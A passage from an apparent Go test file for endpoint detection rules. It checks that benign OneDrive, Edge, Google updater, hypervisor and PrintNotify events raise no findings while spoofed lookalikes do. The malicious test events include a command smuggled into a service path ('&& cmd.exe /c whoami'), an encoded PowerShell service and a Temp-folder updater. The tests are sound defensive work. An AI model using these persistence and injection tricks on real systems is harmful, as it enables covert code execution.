			ID: "p2", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 4002,
			EventType: model.EventProcessCreate, ProcessName: "filecoauth.exe",
			ProcessPath: `C:\Users\alice\AppData\Local\Microsoft\OneDrive\24.100.0512.0001\FileCoAuth.exe`,
		},
		{
			ID: "n2", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(5 * time.Second), PID: 4002,
			EventType: model.EventNetworkConnection, ProcessName: "filecoauth.exe", NetworkDest: "198.51.100.31",
		},
		{
			ID: "p3", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 4003,
			EventType: model.EventProcessCreate, ProcessName: "microsoftedgeupdate.exe",
			ProcessPath: `C:\Users\alice\AppData\Local\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe`,
		},
		{
			ID: "n3", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(5 * time.Second), PID: 4003,
			EventType: model.EventNetworkConnection, ProcessName: "microsoftedgeupdate.exe", NetworkDest: "198.51.100.32",
		},
		{
			ID: "p4", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 4004,
			EventType: model.EventProcessCreate, ProcessName: "googleupdate.exe",
			ProcessPath: `C:\Users\alice\AppData\Local\Google\Update\GoogleUpdate.exe`,
		},
		{
			ID: "n4", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(5 * time.Second), PID: 4004,
			EventType: model.EventNetworkConnection, ProcessName: "googleupdate.exe", NetworkDest: "198.51.100.33",
		},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("benign OneDrive/Edge/Google updater network activity produced findings: %+v", got)
	}

	// Spoofed updater binary in Temp MUST still fire HIGH.
	spoof := []model.Event{
		{
			ID: "ps1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 4100,
			EventType: model.EventProcessCreate, ProcessName: "googleupdate.exe",
			ProcessPath: `C:\Users\alice\AppData\Local\Temp\GoogleUpdate.exe`,
		},
		{
			ID: "ns1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(5 * time.Second), PID: 4100,
			EventType: model.EventNetworkConnection, ProcessName: "googleupdate.exe", NetworkDest: "203.0.113.50",
		},
	}
	if got := r.Evaluate(spoof); len(got) != 1 || got[0].Severity != model.SeverityHigh {
		t.Fatalf("spoofed GoogleUpdate.exe got %+v, want 1 HIGH finding", got)
	}
}

func TestAntiFP_ServicePersistence_HypervisorEdgeAndPrintNotify(t *testing.T) {
	ts := mustTime("2026-04-10T10:00:00Z")
	r := servicePersistence{}

	benign := []model.Event{
		{
			ID: "vm-1", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-1",
			FilePath: `system32\DRIVERS\vmci.sys`,
			Extra:    map[string]string{"service_name": "vmci"},
		},
		{
			ID: "vm-2", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-1",
			FilePath: `\SystemRoot\System32\drivers\vm3dmp_loader.sys`,
			Extra:    map[string]string{"service_name": "vm3dmp_loader"},
		},
		{
			ID: "vm-3", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-1",
			FilePath: `"C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"`,
			Extra:    map[string]string{"service_name": "VMTools"},
		},
		{
			ID: "vm-4", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-1",
			FilePath: `"C:\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe"`,
			Extra:    map[string]string{"service_name": "VMware Alias Manager and Ticket Service"},
		},
		{
			ID: "vb-1", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-2",
			FilePath: `C:\Windows\System32\drivers\VBoxGuest.sys`,
			Extra:    map[string]string{"service_name": "VBoxGuest"},
		},
		{
			ID: "vb-2", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-2",
			FilePath: `C:\Windows\System32\VBoxService.exe`,
			Extra:    map[string]string{"service_name": "VBoxService"},
		},
		{
			ID: "vio-1", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-3",
			FilePath: `system32\drivers\vioscsi.sys`,
			Extra:    map[string]string{"service_name": "vioscsi"},
		},
		{
			ID: "hv-1", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-4",
			FilePath: `System32\drivers\vmbus.sys`,
			Extra:    map[string]string{"service_name": "vmbus"},
		},
		{
			ID: "edge-1", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-1",
			FilePath: `"C:\Program Files (x86)\Microsoft\Edge\Application\120.0.0.0\elevation_service.exe"`,
			Extra:    map[string]string{"service_name": "MicrosoftEdgeElevationService"},
		},
		{
			ID: "edge-2", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-1",
			FilePath: `"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /svc`,
			Extra:    map[string]string{"service_name": "edgeupdate"},
		},
		{
			ID: "prn-1", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-1",
			FilePath: `%SystemRoot%\system32\svchost.exe -k print`,
			Extra:    map[string]string{"service_name": "Printer Extensions and Notifications"},
		},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("benign hypervisor/Edge/PrintNotify services produced findings: %+v", got)
	}

	// Malicious lookalikes MUST STILL fire!
	malicious := []model.Event{
		// Spoofed VMTools binary in Temp
		{
			ID: "bad-1", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-1",
			FilePath: `C:\Users\Public\vmtoolsd.exe`,
			Extra:    map[string]string{"service_name": "VMTools"},
		},
		// Mismatched service name pointing at vmci.sys
		{
			ID: "bad-2", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-1",
			FilePath: `system32\drivers\vmci.sys`,
			Extra:    map[string]string{"service_name": "EvilRootkit"},
		},
		// Chained command on EdgeUpdate service
		{
			ID: "bad-3", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-1",
			FilePath: `"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /svc && cmd.exe /c whoami`,
			Extra:    map[string]string{"service_name": "edgeupdate"},
		},
		// PrintNotify running PowerShell instead of svchost
		{
			ID: "bad-4", EventType: model.EventServiceInstall, Timestamp: ts, Host: "VM-1",
			FilePath:    `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -enc AAAA`,
			ProcessName: "powershell.exe",
			Extra:       map[string]string{"service_name": "PrintNotify"},
		},
	}
	if got := r.Evaluate(malicious); len(got) != len(malicious) {
		t.Fatalf("malicious hypervisor/Edge/PrintNotify lookalikes got %d findings, want %d: %+v", len(got), len(malicious), got)
	}
}
